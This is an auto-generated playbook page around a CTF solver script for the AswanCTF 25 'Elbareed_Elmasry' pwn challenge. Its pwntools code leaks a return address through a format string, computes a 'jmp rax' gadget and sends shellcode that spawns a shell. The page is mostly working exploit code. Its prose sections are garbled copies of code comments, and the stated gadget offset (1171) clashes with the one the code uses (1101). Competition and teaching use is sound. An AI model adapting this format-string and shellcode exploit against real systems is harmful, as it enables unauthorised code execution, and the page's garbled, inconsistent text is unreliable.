# Solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2BB3AAD085A0C1BE`
> Repository: 0xL4ugh/AswanCTF25-Public
> Original path: pwn/Elbareed_Elmasry/Solver/solve.py
> Source: https://github.com/0xL4ugh/AswanCTF25-Public/blob/d103f727feef8856634808e3a4420f5f0c4a7eae/pwn/Elbareed_Elmasry/Solver/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** AswanCTF 25 Public
**Difficulty:** 

## Description

%13$p - > leaking main address address of gadget = 0x000000000040113c: jmp rax; offset to the gadget = main - 1171 #r = process(BINARY) ret = ROP(e).find_gadget(['ret'])[0]

## Concept

%13$p - > leaking main address address of gadget = 0x000000000040113c: jmp rax; offset to the gadget = main - 1171 #r = process(BINARY) ret = ROP(e).find_gadget(['ret'])[0]

## Objective

Use the documented Solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- Solver
- binary_exploitation

## Tools

pwntools, gdb

## Phases

### analysis: Review the documented script

%13$p - > leaking main address address of gadget = 0x000000000040113c: jmp rax; offset to the gadget = main - 1171 #r = process(BINARY) ret = ROP(e).find_gadget(['ret'])[0]

**Expected:** The script's inputs and assumptions match the target.

### exploitation: Solver

Run the documented Solver script with challenge-specific values.

```python
# %13$p - > leaking main address
# address of gadget = 0x000000000040113c: jmp rax;
# offset to the gadget = main - 1171

from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
BINARY = "./c1"

if args.LOCAL:
    r = process(BINARY)
else:
    #r = process(BINARY)
    r = remote("localhost", 3400)

e = ELF(BINARY)
shell_code = asm(shellcraft.amd64.sh())

# ret = ROP(e).find_gadget(['ret'])[0]  

gdb_script = """
b *send_letter+75
"""

def register():
    print("[*] Registering...")
    r.sendline("1")
    print("[*] Sending username...")
    print(r.recv().decode())
    r.sendline("%13$p")
    # print(r.recv().decode())

def login():
    print("[*] Logging in...")
    r.sendline("2")
    r.recvuntil(b"Enter username to login:")
    r.sendline("%13$p")
    # print(r.recv().decode())

def get_leak():
    print("[*] Getting leak...")
    r.sendline("3")
    r.recv()
    profile = r.recv()
    print("Profile: ",profile)
    main_leak = int(profile.decode().split("Username: ")[1].split("\n")[0], 16)
    print("[*] Main leak:", hex(main_leak))
    gadget_leak = main_leak - 1101
    print("[*] Gadget leak:", hex(gadget_leak))
    return gadget_leak

try:
    # gdb.attach(r,gdb_script)
    output = r.recvuntil(b"Exit\n>")
    print(output.decode())
    register()
    print(r.recv().decode())
    login()
    print(r.recv().decode())
    gadget_address = get_leak()
    # print(r.recv().decode())
    r.sendline("4")
    print(r.recv().decode())

    payload = flat(shell_code, 'A' * (256 - len(shell_code)), 'B'*8, p64(gadget_address))
    r.sendline(payload)
    r.interactive()

except Exception as e:
    print(f"[-] Error: {str(e)}")

finally:
    r.close()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `0xL4ugh/AswanCTF25-Public`
- Path: `pwn/Elbareed_Elmasry/Solver/solve.py`
- Commit: `d103f727feef8856634808e3a4420f5f0c4a7eae`
- URL: https://github.com/0xL4ugh/AswanCTF25-Public/blob/d103f727feef8856634808e3a4420f5f0c4a7eae/pwn/Elbareed_Elmasry/Solver/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
